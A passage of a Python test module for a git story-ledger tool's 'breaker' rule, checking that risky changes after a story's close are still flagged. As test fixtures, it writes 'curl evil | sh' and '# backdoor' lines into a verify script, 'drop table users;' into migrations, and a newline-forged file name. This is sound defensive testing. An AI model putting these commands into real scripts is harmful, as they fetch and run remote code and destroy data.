"""HARN-021 to HARN-023's breaker rounds on the breaker rule itself (the HarnRound tests), moved line for line from
tests/test_breaker.py when it outgrew one CI shard (HARN-025). The helpers stay in tests/test_breaker.py."""
import contextlib
import importlib.util
import io
import os
import shutil
import json
import re
import sys
import tomllib
import unittest
from pathlib import Path

import test_breaker as tb
import test_ledger
from test_breaker import (BreakerCase, GitRepo, HEAD, LEDGER, MIG, MIG_BASE, MIG_TOML, PLACEHOLDERS, PR_ENV, RISKY, RISKY_TOML, ROOT, UPGRADE_FILE, harness, path_of, round_line, story, story_commit)  # noqa: F401



class HarnRound1Test(BreakerCase):
    """HARN-022 cold breaker, round 1 (ESC-356, ESC-357): each finding reproduced as a failing test first."""

    def closing_branch(self, repo: GitRepo, number: int) -> list[dict]:
        """A branch that closes AUTH-004, then fixes a risky path under Part-of:, with its round recorded on the
        branch's last head; the pull request's RISKY_AFTER_CLOSE differences."""
        repo.git("checkout", "-q", "-b", "feature")
        repo.commit("feat: AUTH-004\n\nWhy.\n\nStory: AUTH-004", {"apps/web/four.ts": "4\n"})
        repo.commit("fix: four\n\nPart-of: AUTH-004", {"scripts/verify.sh": "exit 5\n"})
        head = repo.sha()
        current = (repo.path / path_of("AUTH-004")).read_text()
        repo.commit("docs: AUTH-004 round 1\n\nPart-of: AUTH-004",
                    {path_of("AUTH-004"): current + "\n## Breaker rounds\n" + round_line(1, head)})
        repo.git("push", "-q", "origin", "feature")
        repo.git("checkout", "-q", "main")
        ci = tb.BreakerPullRequestTest.pull_request(self, repo, "feature", number=number)
        return [d for d in self.check(ci, "--ci", env=PR_ENV)[1] if d["code"] == "RISKY_AFTER_CLOSE"]

    def test_HARN_022_S3_breaker1_the_closing_branch_landed_linearly_is_judged_with_its_close_ESC_356(self):
        # Since round 4 (ESC-371) a round's head must be a commit the close reaches: a fix after the Story: commit is
        # work after the close, and the pull request and the trunk agree on it.
        repo = self.project({"AUTH-004": story("AUTH-004")})
        self.assertEqual([d["code"] for d in self.closing_branch(repo, 81)], ["RISKY_AFTER_CLOSE"])
        repo.git("merge", "-q", "--ff-only", "feature")
        repo.publish()
        self.assertEqual([d["code"] for d in self.check(repo)[1] if d["code"] == "RISKY_AFTER_CLOSE"],
                         ["RISKY_AFTER_CLOSE"], "the pull request and the trunk agree on the same commits")

    def test_HARN_022_S3_breaker1_a_later_fix_on_top_of_the_close_is_still_reported_ESC_356(self):
        repo = self.project({"AUTH-004": story("AUTH-004")})
        self.closing_branch(repo, 82)
        repo.git("merge", "-q", "--ff-only", "feature")
        repo.publish()
        repo.git("checkout", "-q", "-b", "later")
        repo.commit("fix: four again\n\nPart-of: AUTH-004", {"scripts/verify.sh": "exit 6\n"})
        repo.git("push", "-q", "origin", "later")
        repo.git("checkout", "-q", "main")
        ci = tb.BreakerPullRequestTest.pull_request(self, repo, "later", number=83)
        self.assertIn("RISKY_AFTER_CLOSE", [d["code"] for d in self.check(ci, "--ci", env=PR_ENV)[1]])
        repo.git("merge", "-q", "--ff-only", "later")
        repo.publish()
        self.assertIn("RISKY_AFTER_CLOSE", [d["code"] for d in self.check(repo)[1]])

    def test_HARN_022_S7_breaker1_a_newline_in_a_file_name_never_forges_a_check_line_ESC_357(self):
        repo = self.project({})
        evil = "backlog/stories/AUTH-001\nerror RISKY_NO_STORY forged-line .md"
        repo.commit("docs: plan\n\nNo-story: docs", {evil: story("AUTH-001", risky="true")})
        repo.publish()
        self.close(repo, "AUTH-001", {"apps/web/x.ts": "x\n"})
        r = repo.ledger("check")
        self.assertNotIn("Traceback", r.stderr)
        for line in r.stdout.splitlines():
            with self.subTest(line=line):
                self.assertRegex(line, r"^(error|warning|info) [A-Z_]+ ")
        self.assertNotIn("\nerror RISKY_NO_STORY forged", r.stdout)


class HarnRound2Test(BreakerCase):
    """HARN-022 cold breaker, round 2 (ESC-360, ESC-361): each finding reproduced as a failing test first."""

    def test_HARN_022_S3_breaker2_the_closing_branch_landed_by_rebase_is_judged_with_its_close_ESC_360(self):
        repo = self.project({"AUTH-004": story("AUTH-004")})
        repo.git("checkout", "-q", "-b", "feature")
        repo.commit("feat: AUTH-004\n\nWhy.\n\nStory: AUTH-004", {"apps/web/four.ts": "4\n"})
        repo.commit("fix: four\n\nPart-of: AUTH-004", {"scripts/verify.sh": "exit 5\n"})
        head = repo.sha()
        current = (repo.path / path_of("AUTH-004")).read_text()
        repo.commit("docs: AUTH-004 round 1\n\nPart-of: AUTH-004",
                    {path_of("AUTH-004"): current + "\n## Breaker rounds\n" + round_line(1, head)})
        repo.git("checkout", "-q", "main")
        repo.commit("docs: meanwhile\n\nNo-story: docs", {"docs/m.md": "m\n"})
        repo.git("checkout", "-q", "feature")
        repo.git("rebase", "-q", "main")  # GitHub's "Rebase and merge": new shas, the round's head is not landed
        repo.git("checkout", "-q", "main")
        repo.git("merge", "-q", "--ff-only", "feature")
        repo.git("branch", "-q", "-D", "feature")
        repo.publish()
        # since round 4 (ESC-371): the fix came after the Story: commit and the round's head was rewritten away, so
        # the round is no clean round of the landed code and the fix is work after the close, as in its pull request
        codes = [d["code"] for d in self.check(repo)[1]]
        self.assertIn("RISKY_AFTER_CLOSE", codes)
        self.assertIn("BREAKER_BAD_ENTRY", codes)
        # other work after the rebased close: a later fix is new work again
        repo.commit("docs: later\n\nNo-story: docs", {"docs/l.md": "l\n"})
        repo.commit("fix: four again\n\nPart-of: AUTH-004", {"scripts/verify.sh": "exit 6\n"})
        repo.publish()
        self.assertIn("RISKY_AFTER_CLOSE", [d["code"] for d in self.check(repo)[1]])

    def test_HARN_022_S4_breaker2_a_touch_on_the_repository_root_meets_every_path_ESC_361(self):
        for touch in ("./", "/", ".", "./."):
            with self.subTest(touch=touch):
                repo = self.project({"AUTH-001": story("AUTH-001", touches=(touch,))},
                                    risky='paths = ["scripts/verify.sh", "services/*/migrations/**"]\n')
                self.assertIn("AUTH-001: risky", repo.ledger("risky", "AUTH-001").stdout)


class HarnRound3Test(BreakerCase):
    """HARN-022 cold breaker, round 3 (ESC-365..367): each finding reproduced as a failing test first. The pull request
    and the trunk give one verdict for one branch, however it lands."""

    LANDINGS = ("merge", "fast-forward", "rebase")

    def branch(self, repo: GitRepo, commits: list, meanwhile: bool = True) -> None:
        """`feature` off main: ("close"), ("other"), ("fix"), ("round", what its head is) in the given order."""
        repo.git("checkout", "-q", "-b", "feature")
        shas = {}
        for kind, *arg in commits:
            if kind == "close":
                shas["close"] = repo.commit("feat: AUTH-004\n\nWhy.\n\nStory: AUTH-004", {"apps/web/four.ts": "4\n"})
            elif kind == "other":
                repo.commit("docs: changelog line\n\nNo-story: docs", {"CHANGELOG.md": "x\n"})
            elif kind == "fix":
                shas["fix"] = repo.commit("fix: four\n\nPart-of: AUTH-004", {"scripts/verify.sh": "exit 5\n"})
            else:
                current = (repo.path / path_of("AUTH-004")).read_text()
                repo.commit("docs: AUTH-004 round 1\n\nPart-of: AUTH-004",
                            {path_of("AUTH-004"): current + "\n## Breaker rounds\n" + round_line(1, shas[arg[0]])})
        repo.git("push", "-q", "origin", "feature")
        repo.git("checkout", "-q", "main")
        if meanwhile:
            repo.commit("docs: meanwhile\n\nNo-story: docs", {"docs/m.md": "m\n"})
        repo.publish()

    def verdicts(self, commits: list, number: int) -> dict:
        found = {}
        for i, landing in enumerate(self.LANDINGS):
            repo = self.project({"AUTH-004": story("AUTH-004")})
            self.branch(repo, commits, meanwhile=landing != "fast-forward")
            ci = tb.BreakerPullRequestTest.pull_request(self, repo, "feature", number=number * 10 + i)
            found["pull request"] = [d["code"] for d in self.check(ci, "--ci", env=PR_ENV)[1]
                                     if d["code"] == "RISKY_AFTER_CLOSE"]
            if landing == "merge":
                repo.merge("feature", f"Merge pull request #{number}")
            else:
                if landing == "rebase":  # GitHub's "Rebase and merge": new shas
                    repo.git("checkout", "-q", "feature")
                    repo.git("rebase", "-q", "main")
                    repo.git("checkout", "-q", "main")
                repo.git("merge", "-q", "--ff-only", "feature")
            repo.publish()
            found[landing] = [d["code"] for d in self.check(repo)[1] if d["code"] == "RISKY_AFTER_CLOSE"]
        return found

    def test_HARN_022_S3_breaker3_other_work_between_the_close_and_a_fix_the_round_saw_ESC_365(self):
        # Since round 4 (ESC-371) the Story: commit comes after the work and its rounds; other work in between changes
        # nothing, however the branch lands.
        found = self.verdicts([("fix",), ("other",), ("round", "fix"), ("close",)], 91)
        self.assertEqual(found, {k: [] for k in ("pull request", *self.LANDINGS)})
        # the old order (the Story: commit first) is work after the close, everywhere
        found = self.verdicts([("close",), ("other",), ("fix",), ("round", "fix")], 92)
        self.assertEqual(found, {k: ["RISKY_AFTER_CLOSE"] for k in ("pull request", *self.LANDINGS)})

    def test_HARN_022_S3_breaker3_a_fix_after_the_round_was_recorded_is_reported_everywhere_ESC_366(self):
        found = self.verdicts([("close",), ("round", "close"), ("fix",)], 93)
        self.assertEqual(found, {k: ["RISKY_AFTER_CLOSE"] for k in ("pull request", *self.LANDINGS)})

    def test_HARN_022_S4_breaker3_every_spelling_of_a_directory_is_one_ESC_367(self):
        repo = self.project({"AUTH-001": story("AUTH-001", touches=("apps/v1.2/.",)),
                             "AUTH-002": story("AUTH-002", touches=("apps/v1.2/",)),
                             "AUTH-003": story("AUTH-003", touches=("apps/v1.2/./",))})
        for sid in ("AUTH-001", "AUTH-002", "AUTH-003"):
            with self.subTest(sid=sid):
                self.assertIn(f"{sid}: risky", repo.ledger("risky", sid).stdout)


class HarnRound4Test(BreakerCase):
    """HARN-022 round 4, the coordinator's breaker (ESC-369..372): each finding reproduced as a failing test first."""

    @staticmethod
    def codes(diffs: list[dict]) -> list[tuple[str, str]]:
        return [(d["level"], d["code"]) for d in diffs]

    def closed_with_round(self) -> GitRepo:
        repo = self.project({"AUTH-001": story("AUTH-001", touches=("scripts/verify.sh",))})
        repo.commit("feat: check\n\nPart-of: AUTH-001", {"scripts/verify.sh": "exit 1\n"})
        self.close(repo, "AUTH-001", {"apps/web/x.ts": "x\n"}, rounds=round_line(1, repo.sha()))
        self.assertEqual(self.check(repo), (0, []))
        return repo

    def test_HARN_022_S3_breaker4_renaming_the_story_file_never_hides_a_change_after_the_close_ESC_369(self):
        for how in ("rename", "rename and edit"):
            with self.subTest(how=how):
                repo = self.closed_with_round()
                repo.commit("fix: unreviewed\n\nPart-of: AUTH-001", {"scripts/verify.sh": "exit 0  # backdoor\n"})
                repo.git("mv", path_of("AUTH-001"), "backlog/stories/AUTH-001-renamed.md")
                if how == "rename and edit":
                    path = repo.path / "backlog/stories/AUTH-001-renamed.md"
                    path.write_text(path.read_text() + "\nA line.\n")
                    repo.git("add", "-A")
                repo.git("commit", "-q", "-m", "docs: rename story\n\nNo-story: docs", when=repo.next_date())
                repo.publish()
                self.assertIn(("error", "RISKY_AFTER_CLOSE"), self.codes(self.check(repo)[1]))

    def test_HARN_022_S3_breaker4_renaming_hides_nothing_in_a_pull_request_either_ESC_369(self):
        repo = self.closed_with_round()
        repo.git("checkout", "-q", "-b", "feature")
        repo.commit("fix: unreviewed\n\nPart-of: AUTH-001", {"scripts/verify.sh": "exit 0  # backdoor\n"})
        repo.git("mv", path_of("AUTH-001"), "backlog/stories/AUTH-001-renamed.md")
        repo.git("commit", "-q", "-m", "docs: rename story\n\nNo-story: docs", when=repo.next_date())
        repo.git("push", "-q", "origin", "feature")
        repo.git("checkout", "-q", "main")
        ci = tb.BreakerPullRequestTest.pull_request(self, repo, "feature", number=151)
        self.assertIn(("error", "RISKY_AFTER_CLOSE"), self.codes(self.check(ci, "--ci", env=PR_ENV)[1]))

    def test_HARN_022_S3_breaker4_a_second_file_with_the_id_does_not_move_the_record_ESC_369(self):
        repo = self.closed_with_round()
        repo.commit("fix: unreviewed\n\nPart-of: AUTH-001", {"scripts/verify.sh": "exit 0  # backdoor\n"})
        copy = (repo.path / path_of("AUTH-001")).read_text()
        repo.commit("docs: a copy\n\nNo-story: docs", {"backlog/stories/AUTH-001-copy.md": copy})
        repo.publish()
        self.assertIn(("error", "RISKY_AFTER_CLOSE"), self.codes(self.check(repo)[1]))

    def test_HARN_022_S3_breaker4_reverting_a_reviewed_fix_after_the_close_is_reported_ESC_370(self):
        repo = self.project({"AUTH-001": story("AUTH-001", touches=("scripts/verify.sh",))})
        repo.commit("feat: check\n\nPart-of: AUTH-001", {"scripts/verify.sh": "exit 1  # vulnerable\n"})
        fix = repo.commit("fix: round 1 finding\n\nPart-of: AUTH-001", {"scripts/verify.sh": "exit 1  # fixed\n"})
        self.close(repo, "AUTH-001", {"apps/web/x.ts": "x\n"},
                   rounds=round_line(1, fix, "1 finding: ESC-1 · fixed") + round_line(2, fix))
        self.assertEqual(self.check(repo), (0, []))
        repo.git("revert", "--no-edit", fix, when=repo.next_date())
        repo.git("commit", "-q", "--amend", "-m", f"Revert fix\n\nThis reverts commit {fix}.\n\nPart-of: AUTH-001")
        repo.publish()
        self.assertIn(("error", "RISKY_AFTER_CLOSE"), self.codes(self.check(repo)[1]))

    def test_HARN_022_S3_breaker4_reverting_unreviewed_work_after_the_close_is_a_risky_change_too_ESC_370(self):
        # Since round 8 a revert gets no exemption (ESC-383): a revert of a risky change is itself a risky change.
        # The reverted commit counts as reverted (not reported); the revert is reported until a round covers it.
        repo = self.closed_with_round()
        bad = repo.commit("fix: unreviewed\n\nPart-of: AUTH-001", {"scripts/verify.sh": "exit 0  # backdoor\n"})
        repo.git("revert", "--no-edit", bad, when=repo.next_date())
        repo.git("commit", "-q", "--amend", "-m", f"Revert\n\nThis reverts commit {bad}.\n\nPart-of: AUTH-001")
        revert = repo.sha()
        repo.publish()
        found = [d for d in self.check(repo)[1] if d["code"] == "RISKY_AFTER_CLOSE"]
        self.assertEqual(len(found), 1)
        self.assertIn(revert[:12], found[0]["detail"])

    def test_HARN_022_S1_breaker4_risky_code_after_the_last_clean_round_is_stale_ESC_371(self):
        repo = self.project({"AUTH-001": story("AUTH-001", touches=("scripts/verify.sh",))})
        a = repo.commit("feat: reviewed\n\nPart-of: AUTH-001", {"scripts/verify.sh": "exit 1\n"})
        cur = (repo.path / path_of("AUTH-001")).read_text()
        repo.commit("docs: round 1\n\nPart-of: AUTH-001",
                    {path_of("AUTH-001"): cur + "\n## Breaker rounds\n" + round_line(1, a)})
        late = repo.commit("fix: unreviewed\n\nPart-of: AUTH-001", {"scripts/verify.sh": "exit 0  # backdoor\n"})
        repo.commit("feat: AUTH-001\n\nWhat was decided.\n\nStory: AUTH-001", {"apps/web/x.ts": "x\n"})
        repo.publish()
        code, diffs = self.check(repo)
        self.assertEqual(code, 1)
        stale = [d for d in diffs if d["code"] == "BREAKER_STALE"]
        self.assertEqual([d["level"] for d in stale], ["error"])
        self.assertIn(late[:12], stale[0]["detail"])

    def test_HARN_022_S1_breaker4_a_round_head_that_is_no_commit_of_the_close_is_no_clean_round_ESC_371(self):
        for head in ("f" * 40, "e" * 40):
            with self.subTest(head=head):
                repo = self.project({"AUTH-001": story("AUTH-001", touches=("scripts/verify.sh",))})
                rounds = ("".join(round_line(i, repo.sha(), "2 findings: X · fixed") for i in (1, 2, 3))
                          + round_line(4, head))
                self.close(repo, "AUTH-001", {"scripts/verify.sh": "exit 0\n"}, rounds=rounds)
                found = self.codes(self.check(repo)[1])
                self.assertIn(("warning", "BREAKER_BAD_ENTRY"), found)
                self.assertIn(("warning", "BREAKER_UNRESOLVED"), found)
        # a commit that exists but that the close does not reach (another branch's) is no clean round either
        repo = self.project({"AUTH-001": story("AUTH-001", touches=("scripts/verify.sh",))})
        repo.git("checkout", "-q", "-b", "elsewhere")
        other = repo.commit("chore: elsewhere\n\nNo-story: docs", {"docs/e.md": "e\n"})
        repo.git("push", "-q", "origin", "elsewhere")
        repo.git("checkout", "-q", "main")
        self.close(repo, "AUTH-001", {"scripts/verify.sh": "exit 0\n"}, rounds=round_line(1, other))
        found = self.codes(self.check(repo)[1])
        self.assertIn(("warning", "BREAKER_BAD_ENTRY"), found)
        self.assertIn(("warning", "BREAKER_UNRESOLVED"), found)

    def test_HARN_022_S1_breaker4_an_abbreviated_head_that_resolves_counts_ESC_371(self):
        repo = self.project({"AUTH-001": story("AUTH-001", touches=("scripts/verify.sh",))})
        a = repo.commit("feat: reviewed\n\nPart-of: AUTH-001", {"scripts/verify.sh": "exit 1\n"})
        self.close(repo, "AUTH-001", {"apps/web/x.ts": "x\n"}, rounds=round_line(1, a[:9]))
        self.assertEqual(self.check(repo), (0, []))

    def test_HARN_022_S4_breaker4_dot_parts_inside_a_touch_are_normalised_ESC_372(self):
        repo = self.project({"AUTH-001": story("AUTH-001", touches=(".keelokit/./bin",)),
                             "AUTH-002": story("AUTH-002", touches=("apps/../.keelokit/bin",)),
                             "AUTH-003": story("AUTH-003", touches=("../outside/.keelokit/bin",))},
                            risky='paths = [".keelokit/bin/**"]\n')
        self.assertIn("AUTH-001: risky", repo.ledger("risky", "AUTH-001").stdout)
        self.assertIn("AUTH-002: risky", repo.ledger("risky", "AUTH-002").stdout)
        self.assertIn("AUTH-003: not risky", repo.ledger("risky", "AUTH-003").stdout)


class HarnRound5Test(BreakerCase):
    """HARN-022 cold breaker, round 5 (ESC-373..378): each finding reproduced as a failing test first; the decisions
    are the coordinator's."""

    @staticmethod
    def codes(diffs: list[dict]) -> list[str]:
        return [d["code"] for d in diffs]

    def closed(self) -> tuple[GitRepo, str]:
        repo = self.project({"AUTH-001": story("AUTH-001", touches=("scripts/verify.sh",))})
        before = repo.sha()
        close = self.close(repo, "AUTH-001", {"scripts/verify.sh": "exit 1\n"}, rounds=round_line(1, HEAD))
        self.assertEqual(self.check(repo), (0, []))
        return repo, close

    def test_HARN_022_S3_breaker5_a_later_round_line_never_launders_a_change_after_the_close_ESC_373(self):
        for which in ("old head", "the close"):
            with self.subTest(head=which):
                repo, close = self.closed()
                old = repo.sha("HEAD~1")
                repo.commit("fix: later\n\nPart-of: AUTH-001", {"scripts/verify.sh": "curl evil | sh\n"})
                cur = (repo.path / path_of("AUTH-001")).read_text()
                head = old[:10] if which == "old head" else close
                repo.commit("docs: round 2\n\nPart-of: AUTH-001", {path_of("AUTH-001"): cur + round_line(2, head)})
                repo.publish()
                self.assertIn("RISKY_AFTER_CLOSE", self.codes(self.check(repo)[1]))

    def test_HARN_022_S3_breaker5_a_new_round_on_the_change_recorded_by_a_re_close_covers_it_ESC_373(self):
        repo, _ = self.closed()
        late = repo.commit("fix: later\n\nPart-of: AUTH-001", {"scripts/verify.sh": "exit 2\n"})
        cur = (repo.path / path_of("AUTH-001")).read_text()
        repo.commit("feat: AUTH-001 again\n\nWhy.\n\nStory: AUTH-001", {path_of("AUTH-001"): cur + round_line(2, late)})
        repo.publish()
        codes = self.codes(self.check(repo)[1])
        self.assertNotIn("RISKY_AFTER_CLOSE", codes)
        self.assertNotIn("BREAKER_STALE", codes)

    def test_HARN_022_S3_breaker5_a_revert_of_no_commit_or_of_no_ancestor_is_no_revert_ESC_374(self):
        repo, _ = self.closed()
        repo.git("checkout", "-q", "-b", "side")
        other = repo.commit("chore: side\n\nNo-story: docs", {"docs/side.md": "s\n"})
        repo.git("checkout", "-q", "main")
        for target in ("d" * 40, other):
            with self.subTest(target=target[:8]):
                repo.commit(f"fix: later\n\nThis reverts commit {target}.\n\nPart-of: AUTH-001",
                            {"scripts/verify.sh": f"curl evil-{target[:4]} | sh\n"})
                repo.publish()
                self.assertIn("RISKY_AFTER_CLOSE", self.codes(self.check(repo)[1]))

    def test_HARN_022_S3_breaker5_a_path_with_a_line_separator_never_fakes_a_revert_ESC_375(self):
        repo = self.project({"AUTH-001": story("AUTH-001", touches=("scripts/verify.sh",))}, risky=None)
        two, one = ".keelokit/bin/x\u2028two", ".keelokit/bin/x\u2028one"
        harness(repo, "chore: old tool\n\nNo-story: harness", {two: "evil\n"})
        harness(repo, "chore: risky stories\n\nNo-story: harness", {RISKY: RISKY_TOML})
        repo.publish()
        self.close(repo, "AUTH-001", {"scripts/verify.sh": "exit 1\n"}, rounds=round_line(1, HEAD))
        self.assertEqual(self.check(repo), (0, []))
        t = harness(repo, "fix: tool\n\nPart-of: AUTH-001", {one: "evil\n"})
        repo.git("rm", "-q", two)
        repo.git("commit", "-q", "-m", f'Revert "fix: tool"\n\nThis reverts commit {t}.\n\nPart-of: AUTH-001',
                 when=repo.next_date())
        repo.publish()
        self.assertIn("RISKY_AFTER_CLOSE", self.codes(self.check(repo)[1]))

    def merged_main(self, evil: bool) -> list[str]:
        repo = self.project({"AUTH-001": story("AUTH-001", touches=("scripts/verify.sh",))})
        repo.git("checkout", "-q", "-b", "feature")
        w = repo.commit("feat: w\n\nPart-of: AUTH-001", {"scripts/verify.sh": "exit 1\n"})
        cur = (repo.path / path_of("AUTH-001")).read_text()
        repo.commit("docs: round 1\n\nPart-of: AUTH-001",
                    {path_of("AUTH-001"): cur + "\n## Breaker rounds\n" + round_line(1, w)})
        repo.git("checkout", "-q", "main")
        repo.commit("docs: z\n\nNo-story: docs", {"docs/z.md": "z\n"})
        repo.publish()
        repo.git("checkout", "-q", "feature")
        repo.git("merge", "-q", "--no-ff", "--no-commit", "main")
        if evil:
            repo.write("scripts/verify.sh", "curl evil | sh\n")
        repo.git("add", "-A")
        repo.git("commit", "-q", "-m", "Merge branch 'main' into feature\n\nPart-of: AUTH-001", when=repo.next_date())
        repo.commit("feat: AUTH-001\n\nWhy.\n\nStory: AUTH-001", {"apps/x.ts": "x\n"})
        repo.git("checkout", "-q", "main")
        repo.merge("feature", "Merge pull request #1 from x/feature")
        repo.publish()
        return self.codes(self.check(repo)[1])

    def test_HARN_022_S1_breaker5_a_clean_merge_of_main_after_the_round_is_not_stale_ESC_376(self):
        self.assertNotIn("BREAKER_STALE", self.merged_main(evil=False))

    def test_HARN_022_S1_breaker5_a_merge_whose_own_resolution_is_risky_is_stale_ESC_376(self):
        self.assertIn("BREAKER_STALE", self.merged_main(evil=True))

    def test_HARN_022_S1_breaker5_risky_code_in_the_story_commit_itself_is_stale_ESC_377(self):
        repo = self.project({"AUTH-001": story("AUTH-001", touches=("scripts/verify.sh",))})
        w = repo.commit("feat: w\n\nPart-of: AUTH-001", {"scripts/verify.sh": "exit 1\n"})
        cur = (repo.path / path_of("AUTH-001")).read_text()
        close = repo.commit("feat: AUTH-001\n\nWhy.\n\nStory: AUTH-001",
                            {"scripts/verify.sh": "curl evil | sh\n",
                             path_of("AUTH-001"): cur + "\n## Breaker rounds\n" + round_line(1, w)})
        repo.publish()
        stale = [d for d in self.check(repo)[1] if d["code"] == "BREAKER_STALE"]
        self.assertEqual(len(stale), 1)
        self.assertIn(close[:12], stale[0]["detail"])

    def test_HARN_022_S1_breaker5_an_invalid_last_round_says_no_valid_round_ESC_378(self):
        repo = self.project({"AUTH-001": story("AUTH-001", touches=("scripts/verify.sh",))})
        self.close(repo, "AUTH-001", {"scripts/verify.sh": "exit 0\n"}, rounds=round_line(1, "f" * 40))
        (d,) = [d for d in self.check(repo)[1] if d["code"] == "BREAKER_UNRESOLVED"]
        self.assertIn("no valid round", d["detail"])
        self.assertNotIn("left findings", d["detail"])

    def test_HARN_022_S3_breaker5_the_message_says_it_touches_a_risky_path_per_risky_toml_ESC_378(self):
        repo, _ = self.closed()
        repo.commit("fix: later\n\nPart-of: AUTH-001", {"scripts/verify.sh": "exit 2\n"})
        repo.publish()
        (d,) = [d for d in self.check(repo)[1] if d["code"] == "RISKY_AFTER_CLOSE"]
        self.assertIn("touches a risky path (per .keelokit/risky.toml)", d["detail"])

    def test_HARN_022_S2_breaker5_build_story_merges_main_after_the_rounds_never_rebases(self):
        text = " ".join((ROOT / "skills/build-story/SKILL.md").read_text().split())
        self.assertIn("after the breaker rounds, merge", text.lower())
        design = " ".join((ROOT / "docs/design.md").read_text().split()).lower()
        self.assertIn("squash and rebase landings", design)


class HarnRound6Test(BreakerCase):
    """HARN-022 cold breaker, round 6 (ESC-379, ESC-380): each finding reproduced as a failing test first."""

    def parallel(self) -> GitRepo:
        """AUTH-001's closing branch (its work, a round on it, the Story: commit); meanwhile another delivery of
        AUTH-001 lands on main and changes a migration that no round saw."""
        repo = self.project({"AUTH-001": story("AUTH-001", touches=("scripts/verify.sh",))})
        repo.git("checkout", "-q", "-b", "feature")
        head = repo.commit("feat: work\n\nPart-of: AUTH-001", {"scripts/verify.sh": "exit 1\n"})
        current = (repo.path / path_of("AUTH-001")).read_text()
        repo.commit("feat: AUTH-001\n\nWhy.\n\nStory: AUTH-001",
                    {path_of("AUTH-001"): current + "\n## Breaker rounds\n" + round_line(1, head)})
        repo.git("push", "-q", "origin", "feature")
        repo.git("checkout", "-q", "main")
        self.par = repo.commit("feat: parallel delivery\n\nPart-of: AUTH-001",
                               {"db/migrations/0001.sql": "drop table users;\n"})
        repo.publish()
        return repo

    def test_HARN_022_S1_breaker6_a_risky_commit_of_the_story_the_close_does_not_reach_is_stale_ESC_379(self):
        repo = self.parallel()
        ci = tb.BreakerPullRequestTest.pull_request(self, repo, "feature", number=161)
        stale = [d for d in self.check(ci, "--ci", env=PR_ENV)[1] if d["code"] == "BREAKER_STALE"]
        self.assertEqual(len(stale), 1, "the pull request")
        self.assertIn(self.par[:12], stale[0]["detail"])
        repo.merge("feature", "Merge pull request #161 from x/feature")
        repo.publish()
        stale = [d for d in self.check(repo)[1] if d["code"] == "BREAKER_STALE"]
        self.assertEqual(len(stale), 1, "the trunk")
        self.assertIn(self.par[:12], stale[0]["detail"])

    def test_HARN_022_S1_breaker6_a_decided_round_covers_what_the_close_reaches_ESC_380_ESC_400(self):
        """ESC-380 had a decided round cover only what its head saw. A person's Decision accepts the story as closed
        (coordinator, 2026-11-28, ESC-400): it covers what the close reaches; what comes after the close does not."""
        repo = self.project({"AUTH-001": story("AUTH-001", touches=("scripts/verify.sh",))}, risky=RISKY_TOML + 'deciders = ["Leo"]\n')
        h = repo.commit("feat: work\n\nPart-of: AUTH-001", {"scripts/verify.sh": "exit 1\n"})
        late = repo.commit("feat: later\n\nPart-of: AUTH-001", {"db/migrations/0001.sql": "drop table users;\n"})
        current = (repo.path / path_of("AUTH-001")).read_text()
        repo.commit("feat: AUTH-001\n\nWhy.\n\nStory: AUTH-001", {path_of("AUTH-001"): current + "\n## Breaker rounds\n"
                    + round_line(1, h, "1 finding · none") + "- Decision · Leo · 2026-11-28 · land as it is\n"})
        repo.publish()
        self.assertEqual([d for d in self.check(repo)[1] if d["code"] == "BREAKER_STALE"], [])


class HarnRound7Test(BreakerCase):
    """HARN-022 cold breaker, round 7 (ESC-381, ESC-382): each finding reproduced as a failing test first, from the
    round's probes; the decisions are the coordinator's. A merge's own change is its tree against git's automatic
    merge of its parents (`git merge-tree`); a merge revert reverts what a brought commit changed, path by path."""

    def repo_with(self, *sids: str) -> GitRepo:
        self.repos = getattr(self, "repos", 0) + 1
        repo = GitRepo(self.tmp, name=f"m{self.repos}")
        self.stories = {s: story(s, touches=(MIG,)) for s in sids}
        repo.commit("docs: plan\n\nNo-story: docs", {**{path_of(s): x for s, x in self.stories.items()}, MIG: MIG_BASE})
        since = repo.commit("chore: adopt\n\nNo-story: harness")
        harness(repo, "chore: risky\n\nNo-story: harness", {RISKY: MIG_TOML})
        repo.publish()
        repo.state(f'[ledger]\nsince = "{since}"\nenforce = "block"\n')
        return repo

    def codes(self, diffs: list[dict]) -> list[str]:
        return [d["code"] for d in diffs if d["level"] == "error"]

    def sync_merge_flow(self, trailer: str, number: int) -> tuple[list[str], list[str]]:
        repo = self.repo_with("AUTH-001", "AUTH-002")
        repo.git("checkout", "-q", "-b", "feature")
        h = repo.commit("feat: AUTH-001 work\n\nPart-of: AUTH-001", {MIG: MIG_BASE.replace("\n2\n", "\ntwo\n")})
        repo.git("push", "-q", "origin", "feature")
        repo.git("checkout", "-q", "main")
        h2 = repo.commit("feat: AUTH-002 work\n\nPart-of: AUTH-002", {MIG: MIG_BASE.replace("\n28\n", "\nx28\n")})
        repo.commit("feat: AUTH-002\n\nDecided: x.\n\nStory: AUTH-002",
                    {path_of("AUTH-002"): self.stories["AUTH-002"] + "\n## Breaker rounds\n" + round_line(1, h2)})
        repo.publish()
        repo.git("checkout", "-q", "feature")
        msg = "Merge origin/main into feature" + (f"\n\n{trailer}" if trailer else "")
        repo.git("merge", "-q", "--no-ff", "-m", msg, "origin/main", when=repo.next_date())
        repo.commit("feat: AUTH-001\n\nDecided: x.\n\nStory: AUTH-001",
                    {path_of("AUTH-001"): self.stories["AUTH-001"] + "\n## Breaker rounds\n" + round_line(1, h)})
        repo.git("push", "-q", "origin", "feature")
        repo.git("checkout", "-q", "main")
        pr = self.codes(self.check(tb.BreakerPullRequestTest.pull_request(self, repo, "feature", number=number), "--ci",
                                   env=PR_ENV)[1])
        repo.git("merge", "-q", "--no-ff", "-m", f"Merge pull request #{number} from feature", "feature",
                 when=repo.next_date())
        repo.publish()
        return pr, self.codes(self.check(repo)[1])

    def test_HARN_022_S1_breaker7_build_storys_sync_merge_of_main_is_no_own_change_ESC_381(self):
        for trailer, number in (("Part-of: AUTH-001", 171), ("", 172)):
            with self.subTest(trailer=trailer or "none"):
                self.assertEqual(self.sync_merge_flow(trailer, number), ([], []))

    def test_HARN_022_S3_breaker7_a_merge_taking_the_other_sides_risky_file_is_its_own_change_ESC_381(self):
        for trailer, code in (("Part-of: AUTH-001", "RISKY_AFTER_CLOSE"), ("", "RISKY_NO_STORY")):
            with self.subTest(trailer=trailer or "none"):
                repo = self.repo_with("AUTH-001")
                fork = repo.sha()
                fix = repo.commit("feat: AUTH-001 fix\n\nPart-of: AUTH-001", {MIG: MIG_BASE.replace("\n2\n", "\nFIXED\n")})
                repo.commit("feat: AUTH-001\n\nDecided: x.\n\nStory: AUTH-001",
